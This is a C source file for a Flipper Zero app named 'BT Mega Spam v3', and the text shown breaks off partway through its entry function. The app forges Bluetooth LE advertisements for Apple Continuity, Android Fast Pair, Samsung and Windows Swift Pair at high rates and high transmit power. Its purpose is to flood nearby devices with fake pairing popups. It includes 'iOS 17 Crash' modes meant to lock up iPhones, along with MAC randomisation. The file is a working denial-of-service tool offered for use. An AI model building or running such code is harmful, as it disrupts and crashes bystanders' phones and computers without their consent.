/* BT Mega Spam v3 - real Apple Continuity packets, maximum range.
 * Based on reverse-engineered formats from furiousMAC/continuity + ECTO-1A/AppleJuice.
 * No ESP32 needed. GapAddressTypePublic for max range.
 */

#include <furi.h>
#include <furi_hal.h>
#include <furi_hal_bt.h>
#include <furi_hal_power.h>
#include <furi_hal_random.h>
#include <extra_beacon.h>
#include <gui/gui.h>
#include <notification/notification.h>
#include <notification/notification_messages.h>
#include <stdio.h>
#include <stdlib.h>
#include <string.h>

#define TAG "BtMegaSpam"
#define SPAM_MAX_PACKET 31
#define SPAM_MODE_COUNT 50
#define INTENSITY_COUNT 6

/* Continuity types from Apple spec */
#define CONT_AIRDROP          0x05
#define CONT_PROXIMITY_PAIR   0x07
#define CONT_AIRPLAY_TARGET   0x09
#define CONT_HANDOFF          0x0C
#define CONT_TETHERING        0x0E
#define CONT_NEARBY_ACTION    0x0F
#define CONT_NEARBY_INFO      0x10

/* Nearby Action IDs */
#define NA_VISION_PRO         0x24
#define NA_APPLE_WATCH        0x05
#define NA_APPLETV_CONNECT    0x27
#define NA_APPLETV_JOIN       0x20
#define NA_APPLETV_AUDIO      0x19
#define NA_APPLETV_COLOR      0x1E
#define NA_SETUP_IPHONE       0x09
#define NA_SIGNIN             0x2F
#define NA_TRANSFER_NUMBER    0x02
#define NA_HOMEPOD_SETUP      0x0B
#define NA_SETUP_APPLETV      0x01
#define NA_PAIR_APPLETV       0x06
#define NA_HOMEKIT_APPLETV    0x0D
#define NA_APPLEID_APPLETV    0x2B
#define NA_APPLETV_AUTOFILL   0x13

typedef enum {
    ModeProximityPair,
    ModeNearbyAction,
    ModeNearbyInfo,
    ModeAirDrop,
    ModeHandoff,
    ModeAirplayTarget,
    ModeTethering,
    ModeCustomCrash,
    ModeFastPair,
    ModeEasySetup,
    ModeSwiftPair,
    ModeNameFlood,
    ModeFindMy,
    ModeSink,
} ModeKind;

typedef struct {
    const char* name;
    ModeKind kind;
    uint16_t param; /* model for PP, action for NA, etc */
    uint8_t  flags;
} SpamMode;

/* Proximity Pair models: 16-bit model code */
static const uint16_t pp_models[] = {
    0x0E20, /* AirPods Pro */
    0x1420, /* AirPods Pro 2 */
    0x1320, /* AirPods 3 */
    0x0F20, /* AirPods 2 */
    0x0220, /* AirPods */
    0x0A20, /* AirPods Max */
    0x0B20, /* Powerbeats Pro */
    0x0320, /* Powerbeats 3 */
    0x0C20, /* Beats Solo Pro */
    0x1120, /* Beats Studio Buds */
    0x1220, /* Beats Fit Pro */
    0x1020, /* Beats Flex */
    0x0520, /* Beats X */
    0x0620, /* Beats Solo 3 */
    0x0920, /* Beats Studio 3 */
    0x1720, /* Beats Studio Pro */
    0x1620, /* Beats Studio Buds+ */
    0x0055, /* AirTag */
    0x0030, /* Hermes AirTag */
};
#define PP_MODELS_COUNT COUNT_OF(pp_models)

static const SpamMode modes[SPAM_MODE_COUNT] = {
    {"ALL / SINK",            ModeSink,             0x0000, 0x00},
    /* Proximity Pair - pairing popup, no cooldown */
    {"AirPods Pro",           ModeProximityPair,    0x0E20, 0x07},
    {"AirPods Pro 2",         ModeProximityPair,    0x1420, 0x07},
    {"AirPods 3",             ModeProximityPair,    0x1320, 0x07},
    {"AirPods 2",             ModeProximityPair,    0x0F20, 0x07},
    {"AirPods",               ModeProximityPair,    0x0220, 0x07},
    {"AirPods Max",           ModeProximityPair,    0x0A20, 0x07},
    {"Powerbeats Pro",        ModeProximityPair,    0x0B20, 0x07},
    {"Beats Fit Pro",         ModeProximityPair,    0x1220, 0x07},
    {"Beats Studio Buds",     ModeProximityPair,    0x1120, 0x07},
    {"AirTag",                ModeProximityPair,    0x0055, 0x05},
    {"PP Random",             ModeProximityPair,    0xFFFF, 0x07},
    /* Nearby Action - banner popup, long range */
    {"Vision Pro",            ModeNearbyAction,     NA_VISION_PRO,       0xC0},
    {"Apple Watch",           ModeNearbyAction,     NA_APPLE_WATCH,      0xC0},
    {"Transfer Number",       ModeNearbyAction,     NA_TRANSFER_NUMBER,  0xC0},
    {"HomePod Setup",         ModeNearbyAction,     NA_HOMEPOD_SETUP,    0xC0},
    {"Setup New iPhone",      ModeNearbyAction,     NA_SETUP_IPHONE,     0xC0},
    {"AppleTV Connect",       ModeNearbyAction,     NA_APPLETV_CONNECT,  0xC0},
    {"Join This AppleTV?",    ModeNearbyAction,     NA_APPLETV_JOIN,     0xC0},
    {"AppleTV Audio Sync",    ModeNearbyAction,     NA_APPLETV_AUDIO,    0xC0},
    {"AppleTV Color",         ModeNearbyAction,     NA_APPLETV_COLOR,    0xC0},
    {"Pair AppleTV",          ModeNearbyAction,     NA_PAIR_APPLETV,     0xC0},
    {"Setup AppleTV",         ModeNearbyAction,     NA_SETUP_APPLETV,    0xC0},
    {"AppleTV AutoFill",      ModeNearbyAction,     NA_APPLETV_AUTOFILL, 0xC0},
    {"AppleID AppleTV",       ModeNearbyAction,     NA_APPLEID_APPLETV,  0xC0},
    {"Sign In Other Device",  ModeNearbyAction,     NA_SIGNIN,           0xC0},
    {"HomeKit AppleTV",       ModeNearbyAction,     NA_HOMEKIT_APPLETV,  0xC0},
    {"NA Random",             ModeNearbyAction,     0xFF,                0xC0},
    /* Nearby Info */
    {"Nearby Info",           ModeNearbyInfo,       0x0000, 0x00},
    /* AirDrop */
    {"AirDrop",               ModeAirDrop,          0x0000, 0x00},
    /* Handoff - "Continue on iPhone" */
    {"Handoff",               ModeHandoff,          0x0000, 0x00},
    /* AirPlay Target */
    {"AirPlay Target",        ModeAirplayTarget,    0x0000, 0x00},
    /* Tethering Source - "Hotspot" */
    {"Tethering Hotspot",     ModeTethering,        0x0000, 0x00},
    /* Custom Crash - iOS 17 lockup, long range */
    {"iOS 17 Crash",          ModeCustomCrash,      0x0000, 0x00},
    {"Crash + VisionPro",     ModeCustomCrash,      NA_VISION_PRO,       0xC0},
    {"Crash + TransferNum",   ModeCustomCrash,      NA_TRANSFER_NUMBER,  0xC0},
    {"Crash + HomePod",       ModeCustomCrash,      NA_HOMEPOD_SETUP,    0xC0},
    {"Crash + AppleTV",       ModeCustomCrash,      NA_APPLETV_JOIN,     0xC0},
    /* Android / Samsung / Windows */
    {"Android FastPair",      ModeFastPair,         0x0000, 0x00},
    {"Samsung Buds",          ModeEasySetup,        0x0E00, 0x00},
    {"Samsung Watch",         ModeEasySetup,        0x0F00, 0x00},
    {"Windows SwiftPair",     ModeSwiftPair,        0x0000, 0x00},
    {"Name Flood",            ModeNameFlood,        0x0000, 0x00},
    /* FindMy */
    {"FindMy Network",        ModeFindMy,           0x0010, 0x00},
    /* Extra PP for variety */
    {"PP All Models",         ModeProximityPair,    0xFFFE, 0x07},
    {"PP AirTag Hermes",      ModeProximityPair,    0x0030, 0x05},
};

static const char* flood_names[] = {
    "AirPods Pro", "Galaxy Buds", "Free WiFi", "Samsung TV", "JBL Flip 6",
    "Pixel Buds", "Tesla Model 3", "Mi Band 8", "Sony WH-1000XM5",
    "Xbox Controller", "Tile Mate", "SmartTag2", "Vision Pro", "HomePod",
    "Apple TV", "Magic Keyboard", "AirTag", "iPad Pro", "Apple Watch",
    "Beats Studio", "Pixel Watch", "Galaxy Watch",
};

static const char* intensity_labels[INTENSITY_COUNT] = {
    "SOFT", "NORMAL", "HARD", "TURBO", "INSANE", "MAXIMUM"};
static const uint16_t intensity_ms[INTENSITY_COUNT] = {200, 100, 40, 20, 10, 3};

static const struct {
    const char* label;
    GapAdvPowerLevelInd level;
} powers[] = {
    {"MAX", GapAdvPowerLevel_6dBm},
    {"+4",  GapAdvPowerLevel_4dBm},
    {"0",   GapAdvPowerLevel_0dBm},
};
#define POWER_COUNT COUNT_OF(powers)

/* ---------- packet builders (real Apple Continuity wire formats) ---------- */

/* Proximity Pair: triggers pairing popup, no cooldown, close~medium range */
static uint8_t build_proximity_pair(uint16_t model, uint8_t prefix, uint8_t* out) {
    /* Pick random model if 0xFFFF */
    uint16_t m = model;
    if(m == 0xFFFF || m == 0xFFFE) {
        m = pp_models[rand() % PP_MODELS_COUNT];
    }
    /* Auto prefix for AirTag models */
    uint8_t pfx = prefix;
    if(pfx == 0x00) {
        if(m == 0x0055 || m == 0x0030) pfx = 0x05;
        else pfx = 0x07;
    }

    uint8_t i = 0;
    out[i++] = 31 - 1;        /* AD length */
    out[i++] = 0xFF;           /* AD Type: Manufacturer Specific */
    out[i++] = 0x4C;           /* Apple Company ID low */
    out[i++] = 0x00;           /* Apple Company ID high */
    out[i++] = CONT_PROXIMITY_PAIR; /* Continuity type 0x07 */
    out[i++] = 25;             /* Continuity payload size */

    out[i++] = pfx;            /* Prefix: 0x07=new, 0x01=not yours, 0x05=airtag */
    out[i++] = (m >> 8) & 0xFF; /* Model high byte */
    out[i++] = m & 0xFF;        /* Model low byte */
    out[i++] = 0x55;            /* Status */
    out[i++] = ((rand() % 10) << 4) + (rand() % 10); /* Buds battery */
    out[i++] = ((rand() % 8) << 4) + (rand() % 10);  /* Charging + case battery */
    out[i++] = (rand() % 256);  /* Lid open counter */
    out[i++] = (rand() % 256);  /* Device color */
    out[i++] = 0x00;
    furi_hal_random_fill_buf(&out[i], 16); /* Encrypted payload */
    i += 16;
    return i;
}

/* Nearby Action: triggers banner/modal popup, long range (>30m) */
static uint8_t build_nearby_action(uint8_t action, uint8_t flags, uint8_t* out) {
    /* Random action if 0xFF */
    static const uint8_t na_pool[] = {
        NA_VISION_PRO, NA_APPLE_WATCH, NA_APPLETV_CONNECT, NA_APPLETV_JOIN,
        NA_APPLETV_AUDIO, NA_APPLETV_COLOR, NA_SETUP_IPHONE, NA_SIGNIN,
        NA_TRANSFER_NUMBER, NA_HOMEPOD_SETUP, NA_SETUP_APPLETV, NA_PAIR_APPLETV,
        NA_HOMEKIT_APPLETV, NA_APPLEID_APPLETV, NA_APPLETV_AUTOFILL,
    };
    uint8_t act = action;
    if(act == 0xFF) act = na_pool[rand() % COUNT_OF(na_pool)];

    /* Glitch flags for maximum popup trigger */
    uint8_t f = flags ? flags : 0xC0;
    if(act == NA_APPLETV_JOIN && (rand() & 1)) f--;
    if(act == NA_SETUP_IPHONE && (rand() & 1)) f = 0x40;

    uint8_t i = 0;
    out[i++] = 31 - 1;
    out[i++] = 0xFF;
    out[i++] = 0x4C;
    out[i++] = 0x00;
    out[i++] = CONT_NEARBY_ACTION;
    out[i++] = 5; /* payload size */

    out[i++] = f;   /* Action flags */
    out[i++] = act;  /* Action type */
    furi_hal_random_fill_buf(&out[i], 3); /* Auth tag */
    i += 3;
    return i;
}

/* Nearby Info - companion to Nearby Action */
static uint8_t build_nearby_info(uint8_t* out) {
    uint8_t i = 0;
    out[i++] = 31 - 1;
    out[i++] = 0xFF;
    out[i++] = 0x4C;
    out[i++] = 0x00;
    out[i++] = CONT_NEARBY_INFO;
    out[i++] = 5;

    out[i++] = ((rand() % 16) << 4) + (rand() % 16); /* Status flags + action */
    out[i++] = (rand() % 256);
    out[i++] = (rand() % 256);
    out[i++] = (rand() % 256);
    out[i++] = (rand() % 256);
    i += 0; /* already 5 bytes written */
    return i;
}

/* AirDrop - triggers AirDrop sheet */
static uint8_t build_airdrop(uint8_t* out) {
    uint8_t i = 0;
    out[i++] = 31 - 1;
    out[i++] = 0xFF;
    out[i++] = 0x4C;
    out[i++] = 0x00;
    out[i++] = CONT_AIRDROP;
    out[i++] = 18; /* payload size */

    for(int j = 0; j < 8; j++) out[i++] = 0x00;
    out[i++] = 0x01; /* Version */
    out[i++] = (rand() % 256); /* AppleID */
    out[i++] = (rand() % 256);
    out[i++] = (rand() % 256); /* Phone number */
    out[i++] = (rand() % 256);
    out[i++] = (rand() % 256); /* Email hash */
    out[i++] = (rand() % 256);
    out[i++] = (rand() % 256); /* Email2 hash */
    out[i++] = (rand() % 256);
    out[i++] = 0x00;
    return i;
}

/* Handoff - "Continue on <device>" */
static uint8_t build_handoff(uint8_t* out) {
    uint8_t i = 0;
    out[i++] = 31 - 1;
    out[i++] = 0xFF;
    out[i++] = 0x4C;
    out[i++] = 0x00;
    out[i++] = CONT_HANDOFF;
    out[i++] = 14;

    out[i++] = 0x01; /* Version */
    out[i++] = (rand() % 256); /* IV */
    out[i++] = (rand() % 256);
    out[i++] = (rand() % 256); /* AES-GCM auth tag */
    furi_hal_random_fill_buf(&out[i], 10); /* Encrypted payload */
    i += 10;
    return i;
}

/* AirPlay Target - triggers AirPlay popup */
static uint8_t build_airplay_target(uint8_t* out) {
    uint8_t i = 0;
    out[i++] = 31 - 1;
    out[i++] = 0xFF;
    out[i++] = 0x4C;
    out[i++] = 0x00;
    out[i++] = CONT_AIRPLAY_TARGET;
    out[i++] = 6;

    out[i++] = (rand() % 256); /* Flags */
    out[i++] = (rand() % 256); /* Config seed */
    out[i++] = (rand() % 256); /* IPv4 */
    out[i++] = (rand() % 256);
    out[i++] = (rand() % 256);
    out[i++] = (rand() % 256);
    return i;
}

/* Tethering Source - "Personal Hotspot" popup */
static uint8_t build_tethering(uint8_t* out) {
    uint8_t i = 0;
    out[i++] = 31 - 1;
    out[i++] = 0xFF;
    out[i++] = 0x4C;
    out[i++] = 0x00;
    out[i++] = CONT_TETHERING;
    out[i++] = 6;

    out[i++] = 0x01; /* Version */
    out[i++] = (rand() % 256); /* Flags */
    out[i++] = (rand() % 101); /* Battery % */
    out[i++] = 0x00; /* Cell service type */
    out[i++] = (rand() % 8);
    out[i++] = (rand() % 5); /* Signal strength */
    return i;
}

/* Custom Crash - NearbyAction + NearbyInfo in one packet, iOS 17 lockup */
static uint8_t build_custom_crash(uint8_t action, uint8_t flags, uint8_t* out) {
    static const uint8_t na_pool[] = {
        NA_VISION_PRO, NA_APPLE_WATCH, NA_APPLETV_JOIN,
        NA_TRANSFER_NUMBER, NA_HOMEPOD_SETUP, NA_SETUP_IPHONE,
        NA_APPLETV_CONNECT, NA_PAIR_APPLETV, NA_SIGNIN,
    };
    uint8_t act = action ? action : na_pool[rand() % COUNT_OF(na_pool)];
    uint8_t f = flags ? flags : 0xC0;
    if(act == NA_APPLETV_JOIN && (rand() & 1)) f--;
    if(act == NA_SETUP_IPHONE && (rand() & 1)) f = 0x40;

    uint8_t i = 0;
    out[i++] = 31 - 1;
    out[i++] = 0xFF;
    out[i++] = 0x4C;
    out[i++] = 0x00;
    /* Override: we pack NearbyAction + NearbyInfo */
    out[i++] = CONT_NEARBY_ACTION;
    out[i++] = 5;

    out[i++] = f;
    out[i++] = act;
    furi_hal_random_fill_buf(&out[i], 3);
    i += 3;

    /* Terminator */
    out[i++] = 0x00;
    out[i++] = 0x00;

    /* NearbyInfo appended */
    out[i++] = CONT_NEARBY_INFO;
    furi_hal_random_fill_buf(&out[i], 3);
    i += 3;

    /* Pad to 31 */
    while(i < 31) out[i++] = (rand() % 256);
    return i;
}

/* Android FastPair */
static uint8_t build_fastpair(uint8_t* out) {
    uint8_t model[3];
    furi_hal_random_fill_buf(model, 3);
    uint8_t pkt[] = {
        0x03, 0x03, 0x2C, 0xFE,
        0x06, 0x16, 0x2C, 0xFE,
        model[0], model[1], model[2], 0x00,
    };
    memcpy(out, pkt, sizeof(pkt));
    return sizeof(pkt);
}

/* Samsung EasySetup */
static uint8_t build_easysetup(uint8_t role, uint8_t* out) {
    uint8_t pkt[28] = {
        0x1B, 0xFF, 0x75, 0x00, 0x01, 0x00, 0x02, 0x00,
        0x01, 0x01, 0xFF, 0x00, 0x00, 0x43, 0x02, role,
        0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00,
        0x00, 0x00, 0x00, 0x00,
    };
    furi_hal_random_fill_buf(&pkt[16], 4);
    memcpy(out, pkt, sizeof(pkt));
    return sizeof(pkt);
}

/* Windows SwiftPair */
static uint8_t build_swiftpair(uint8_t* out) {
    static const char* names[] = {"Flip", "AirPods", "MX Keys", "Xbox Pad", "Surface", "Pixel"};
    const char* n = names[rand() % COUNT_OF(names)];
    uint8_t nl = (uint8_t)strlen(n);
    uint8_t i = 0;
    out[i++] = 0x03;
    out[i++] = 0x03;
    out[i++] = 0x53;
    out[i++] = 0xFE;
    out[i++] = (uint8_t)(nl + 5);
    out[i++] = 0x16;
    out[i++] = 0x53;
    out[i++] = 0xFE;
    out[i++] = 0x01;
    out[i++] = 0x06;
    memcpy(&out[i], n, nl);
    i += nl;
    return i;
}

/* Name Flood */
static uint8_t build_nameflood(uint8_t* out) {
    const char* n = flood_names[rand() % COUNT_OF(flood_names)];
    uint8_t nl = (uint8_t)strlen(n);
    if(nl > 26) nl = 26;
    uint8_t i = 0;
    out[i++] = 0x02;
    out[i++] = 0x01;
    out[i++] = 0x06;
    out[i++] = (uint8_t)(nl + 1);
    out[i++] = 0x09;
    memcpy(&out[i], n, nl);
    i += nl;
    return i;
}

/* FindMy */
static uint8_t build_findmy(uint8_t status, uint8_t* out) {
    uint8_t i = 0;
    out[i++] = 0x1E;
    out[i++] = 0xFF;
    out[i++] = 0x4C;
    out[i++] = 0x00;
    out[i++] = 0x12; /* FindMy subtype */
    out[i++] = 0x19;
    out[i++] = 0x10;
    out[i++] = status;
    furi_hal_random_fill_buf(&out[i], SPAM_MAX_PACKET - i);
    return SPAM_MAX_PACKET;
}

static uint8_t payload_build(uint8_t mode_index, uint8_t* out) {
    if(mode_index >= SPAM_MODE_COUNT) mode_index = 0;
    const SpamMode* m = &modes[mode_index];

    switch(m->kind) {
    case ModeProximityPair:
        return build_proximity_pair(m->param, m->flags, out);
    case ModeNearbyAction:
        return build_nearby_action((uint8_t)m->param, m->flags, out);
    case ModeNearbyInfo:
        return build_nearby_info(out);
    case ModeAirDrop:
        return build_airdrop(out);
    case ModeHandoff:
        return build_handoff(out);
    case ModeAirplayTarget:
        return build_airplay_target(out);
    case ModeTethering:
        return build_tethering(out);
    case ModeCustomCrash:
        return build_custom_crash((uint8_t)m->param, m->flags, out);
    case ModeFastPair:
        return build_fastpair(out);
    case ModeEasySetup:
        return build_easysetup((uint8_t)m->param, out);
    case ModeSwiftPair:
        return build_swiftpair(out);
    case ModeNameFlood:
        return build_nameflood(out);
    case ModeFindMy:
        return build_findmy((uint8_t)m->param, out);
    case ModeSink:
    default: {
        uint8_t pick = 1 + (uint8_t)(rand() % (SPAM_MODE_COUNT - 1));
        return payload_build(pick, out);
    }
    }
}

/* Hold time: how long to keep same packet before regenerating MAC.
 * PP and NearbyAction: short hold, random MAC only at start for range.
 * Others: regenerate each cycle for variety. */
static uint16_t mode_hold_ms(uint8_t mode_index) {
    switch(modes[mode_index].kind) {
    case ModeProximityPair:  return 800;
    case ModeNearbyAction:   return 700;
    case ModeCustomCrash:    return 600;
    case ModeAirDrop:        return 500;
    case ModeHandoff:        return 500;
    case ModeTethering:      return 400;
    case ModeAirplayTarget:  return 400;
    case ModeNearbyInfo:     return 600;
    default:                 return 300;
    }
}

/* ---------- state ---------- */

typedef struct {
    Gui*            gui;
    ViewPort*       view_port;
    FuriTimer*      anim_timer;
    FuriThread*     thread;
    FuriMutex*      mutex;
    NotificationApp* notification;

    GapExtraBeaconConfig base_config;

    volatile bool   running;
    volatile bool   exiting;
    bool            radio_ok;
    uint8_t         mode;
    uint8_t         intensity;
    uint8_t         power;
    uint32_t        sent;
    uint32_t        start_tick;
    uint8_t         phase;
} SpamApp;

/* ---------- drawing ---------- */

static void draw_text_fit(
    Canvas* canvas,
    uint8_t x,
    uint8_t y,
    const char* str,
    uint8_t max_w,
    Font font) {
    if(!str) return;
    canvas_set_font(canvas, font);
    if(canvas_string_width(canvas, str) <= max_w) {
        canvas_draw_str(canvas, x, y, str);
        return;
    }
    char buf[24];
    size_t len = strlen(str);
    if(len > sizeof(buf) - 1) len = sizeof(buf) - 1;
    memcpy(buf, str, len);
    buf[len] = 0;
    while(len > 0 && canvas_string_width(canvas, buf) > max_w) {
        len--;
        buf[len] = 0;
    }
    canvas_draw_str(canvas, x, y, buf);
}

static void draw_bt_rune(Canvas* canvas, uint8_t cx, uint8_t cy) {
    canvas_draw_line(canvas, cx, cy - 7, cx, cy + 7);
    canvas_draw_line(canvas, cx, cy - 7, cx + 4, cy - 3);
    canvas_draw_line(canvas, cx + 4, cy - 3, cx - 4, cy + 3);
    canvas_draw_line(canvas, cx, cy + 7, cx + 4, cy + 3);
    canvas_draw_line(canvas, cx + 4, cy + 3, cx - 4, cy - 3);
}

static void draw_waves(Canvas* canvas, uint8_t cx, uint8_t cy, uint8_t phase) {
    for(uint8_t i = 0; i < 3; i++) {
        uint8_t r = 9 + ((phase + i * 5) % 15);
        canvas_draw_circle(canvas, cx, cy, r);
    }
}

static void draw_battery(Canvas* canvas, uint8_t pct) {
    canvas_draw_frame(canvas, 112, 2, 13, 8);
    canvas_draw_box(canvas, 125, 4, 2, 4);
    uint8_t fill = (uint8_t)((pct * 9) / 100);
    if(fill) canvas_draw_box(canvas, 113, 3, fill, 6);
}

static void draw_bars(Canvas* canvas, uint8_t x, uint8_t y, uint8_t level) {
    for(uint8_t i = 0; i < INTENSITY_COUNT; i++) {
        uint8_t h = 3 + i * 2;
        if(i <= level) {
            canvas_draw_box(canvas, x + i * 4, y - h, 3, h);
        } else {
            canvas_draw_frame(canvas, x + i * 4, y - h, 3, h);
        }
    }
}

static void draw_callback(Canvas* canvas, void* ctx) {
    SpamApp* app = ctx;
    furi_mutex_acquire(app->mutex, FuriWaitForever);

    bool     running    = app->running;
    bool     radio_ok   = app->radio_ok;
    uint8_t  mode       = app->mode;
    uint8_t  intensity  = app->intensity;
    uint8_t  power      = app->power;
    uint8_t  phase      = app->phase;
    uint32_t sent       = app->sent;
    uint32_t start_tick = app->start_tick;
    if(mode >= SPAM_MODE_COUNT)      mode = 0;
    if(intensity >= INTENSITY_COUNT) intensity = 0;
    if(power >= POWER_COUNT)         power = 0;

    canvas_set_color(canvas, ColorWhite);
    canvas_draw_box(canvas, 0, 0, 128, 64);

    canvas_set_color(canvas, ColorBlack);
    canvas_draw_box(canvas, 0, 0, 128, 12);
    canvas_set_color(canvas, ColorWhite);
    canvas_set_font(canvas, FontSecondary);
    canvas_draw_str(canvas, 3, 10, "BT MEGA SPAM v3");
    draw_battery(canvas, furi_hal_power_get_pct());
    canvas_set_color(canvas, ColorBlack);

    if(running) draw_waves(canvas, 16, 26, phase);
    draw_bt_rune(canvas, 16, 26);
    canvas_draw_disc(canvas, 16, 26, 2);

    draw_text_fit(canvas, 32, 23, modes[mode].name, 78, FontPrimary);

    char idx[12];
    snprintf(idx, sizeof(idx), "%02u/%02u", mode + 1, SPAM_MODE_COUNT);
    canvas_set_font(canvas, FontSecondary);
    canvas_draw_str_aligned(canvas, 126, 33, AlignRight, AlignBottom, idx);

    draw_bars(canvas, 34, 35, intensity);
    draw_text_fit(canvas, 56, 33, intensity_labels[intensity], 36, FontSecondary);

    canvas_draw_line(canvas, 3, 38, 125, 38);

    char line[40];
    if(!radio_ok) {
        snprintf(line, sizeof(line), "BT OFF - enable in settings");
    } else {
        uint32_t pps = 0;
        if(running && start_tick) {
            uint32_t dt = (furi_get_tick() - start_tick) / 1000;
            if(dt > 0) pps = sent / dt;
        }
        snprintf(line, sizeof(line), "TX %s  %lup/s", powers[power].label, (unsigned long)pps);
    }
    draw_text_fit(canvas, 3, 47, line, 122, FontSecondary);

    canvas_set_font(canvas, FontSecondary);
    canvas_draw_str(canvas, 3, 62, "< mode");
    canvas_draw_str_aligned(canvas, 64, 62, AlignCenter, AlignBottom, running ? "STOP" : "START");
    canvas_draw_str_aligned(canvas, 125, 62, AlignRight, AlignBottom, "mode >");

    furi_mutex_release(app->mutex);
}

/* ---------- radio ---------- */

static void make_random_address(uint8_t* addr) {
    furi_hal_random_fill_buf(addr, 6);
    addr[5] |= 0xC0; /* static random */
}

static bool beacon_send(GapExtraBeaconConfig* cfg, const uint8_t* packet, uint8_t len) {
    if(furi_hal_bt_extra_beacon_is_active()) {
        furi_hal_bt_extra_beacon_stop();
    }
    if(!furi_hal_bt_extra_beacon_set_config(cfg)) {
        furi_hal_bt_extra_beacon_stop();
        furi_delay_ms(1);
        if(!furi_hal_bt_extra_beacon_set_config(cfg)) return false;
    }
    if(!furi_hal_bt_extra_beacon_set_data(packet, len)) return false;
    return furi_hal_bt_extra_beacon_start();
}

static int32_t spam_thread(void* ctx) {
    SpamApp* app = ctx;
    uint8_t packet[SPAM_MAX_PACKET];
    GapExtraBeaconConfig cfg = app->base_config;
    uint8_t  len        = 0;
    uint32_t rebuild_at = 0;
    bool     built      = false;
    uint32_t fails      = 0;

    /* For long-range modes (PP, NA, Crash): keep same MAC for entire session
     * to maximize range. Random MAC only resets on mode change. */
    bool mac_locked = false;

    while(app->running) {
        uint8_t intensity = app->intensity;
        if(intensity >= INTENSITY_COUNT) intensity = 0;
        uint16_t gap = intensity_ms[intensity];

        furi_mutex_acquire(app->mutex, FuriWaitForever);
        uint8_t mode  = app->mode;
        uint8_t power = app->power;
        furi_mutex_release(app->mutex);
        if(mode >= SPAM_MODE_COUNT) mode = 0;
        if(power >= POWER_COUNT)    power = 0;

        cfg.adv_power_level     = powers[power].level;
        uint32_t max_ms = (uint32_t)gap + ((uint32_t)gap >> 1); /* gap * 1.5 */
        if(max_ms > 65535) max_ms = 65535;
        cfg.min_adv_interval_ms = gap;
        cfg.max_adv_interval_ms = (uint16_t)max_ms;

        uint32_t now = furi_get_tick();

        /* Determine if this mode benefits from MAC lock (long range) */
        ModeKind kind = modes[mode].kind;
        bool long_range = (kind == ModeProximityPair ||
                           kind == ModeNearbyAction ||
                           kind == ModeCustomCrash ||
                           kind == ModeAirDrop ||
                           kind == ModeHandoff ||
                           kind == ModeNearbyInfo);

        if(!built || now >= rebuild_at) {
            if(long_range && mac_locked) {
                /* Keep existing MAC for max range */
            } else {
                make_random_address(cfg.address);
                mac_locked = long_range;
            }
            len = payload_build(mode, packet);
            built      = true;
            rebuild_at = now + mode_hold_ms(mode);
        }

        if(beacon_send(&cfg, packet, len)) {
            fails = 0;
            furi_mutex_acquire(app->mutex, FuriWaitForever);
            app->sent++;
            furi_mutex_release(app->mutex);
        } else {
            fails++;
            if(fails > 10) {
                furi_delay_ms(30);
                fails     = 0;
                built     = false;
                mac_locked = false;
            }
        }

        furi_thread_flags_wait(1, FuriFlagWaitAny, gap);
        furi_hal_bt_extra_beacon_stop();
    }

    return 0;
}

/* ---------- control ---------- */

static void start_spam(SpamApp* app) {
    if(app->running) return;
    if(!app->radio_ok) {
        notification_message(app->notification, &sequence_single_vibro);
        return;
    }
    app->sent       = 0;
    app->start_tick = furi_get_tick();
    app->running    = true;
    app->thread     = furi_thread_alloc_ex("BtMegaSpam", 4096, spam_thread, app);
    furi_thread_start(app->thread);
    notification_message(app->notification, &sequence_display_backlight_enforce_on);
    notification_message(app->notification, &sequence_blink_start_cyan);
}

static void stop_spam(SpamApp* app) {
    if(!app->running) return;
    app->running = false;
    if(app->thread) {
        furi_thread_flags_set(furi_thread_get_id(app->thread), 1);
        furi_thread_join(app->thread);
        furi_thread_free(app->thread);
        app->thread = NULL;
    }
    if(furi_hal_bt_extra_beacon_is_active()) furi_hal_bt_extra_beacon_stop();
    notification_message(app->notification, &sequence_blink_stop);
    notification_message(app->notification, &sequence_display_backlight_enforce_auto);
}

static void restart_spam(SpamApp* app) {
    bool was_running = app->running;
    stop_spam(app);
    if(was_running) start_spam(app);
}

static void input_callback(InputEvent* event, void* ctx) {
    SpamApp* app = ctx;
    bool     changed      = true;
    bool     need_restart = false;

    furi_mutex_acquire(app->mutex, FuriWaitForever);

    switch(event->type) {
    case InputTypeShort:
        switch(event->key) {
        case InputKeyOk:
            if(app->running) {
                furi_mutex_release(app->mutex);
                stop_spam(app);
                view_port_update(app->view_port);
                return;
            }
            start_spam(app);
            break;
        case InputKeyLeft:
            app->mode = (app->mode + SPAM_MODE_COUNT - 1) % SPAM_MODE_COUNT;
            need_restart = true;
            break;
        case InputKeyRight:
            app->mode = (app->mode + 1) % SPAM_MODE_COUNT;
            need_restart = true;
            break;
        case InputKeyUp:
            app->intensity = (app->intensity + 1) % INTENSITY_COUNT;
            need_restart = true;
            break;
        case InputKeyDown:
            app->intensity = (app->intensity + INTENSITY_COUNT - 1) % INTENSITY_COUNT;
            need_restart = true;
            break;
        case InputKeyBack:
            app->exiting = true;
            furi_mutex_release(app->mutex);
            return;
        default:
            changed = false;
            break;
        }
        break;

    case InputTypeLong:
        if(event->key == InputKeyUp) {
            app->power = (app->power + 1) % POWER_COUNT;
            need_restart = true;
        } else if(event->key == InputKeyDown) {
            app->power = (app->power + POWER_COUNT - 1) % POWER_COUNT;
            need_restart = true;
        } else {
            changed = false;
        }
        break;

    case InputTypeRepeat:
        if(event->key == InputKeyLeft) {
            app->mode = (app->mode + SPAM_MODE_COUNT - 1) % SPAM_MODE_COUNT;
            need_restart = true;
        } else if(event->key == InputKeyRight) {
            app->mode = (app->mode + 1) % SPAM_MODE_COUNT;
            need_restart = true;
        } else {
            changed = false;
        }
        break;

    default:
        changed = false;
        break;
    }

    need_restart = need_restart && app->running;
    furi_mutex_release(app->mutex);

    if(need_restart) restart_spam(app);
    if(changed) view_port_update(app->view_port);
}

static void anim_timer_callback(void* ctx) {
    SpamApp* app = ctx;
    app->phase = (app->phase + 1) % 60;
    view_port_update(app->view_port);
}

/* ---------- entry ---------- */

int32_t bt_mega_spam_app(void* p) {
    UNUSED(p);

    GapExtraBeaconConfig prev_cfg;
    const GapExtraBeaconConfig* prev_ptr = furi_hal_bt_extra_beacon_get_config();
    if(prev_ptr) memcpy(&prev_cfg, prev_ptr, sizeof(prev_cfg));
    uint8_t prev_data[EXTRA_BEACON_MAX_DATA_SIZE];
    uint8_t prev_len = furi_hal_bt_extra_beacon_get_data(prev_data);
    bool    prev_active = furi_hal_bt_extra_beacon_is_active();
    if(prev_active) furi_hal_bt_extra_beacon_stop();

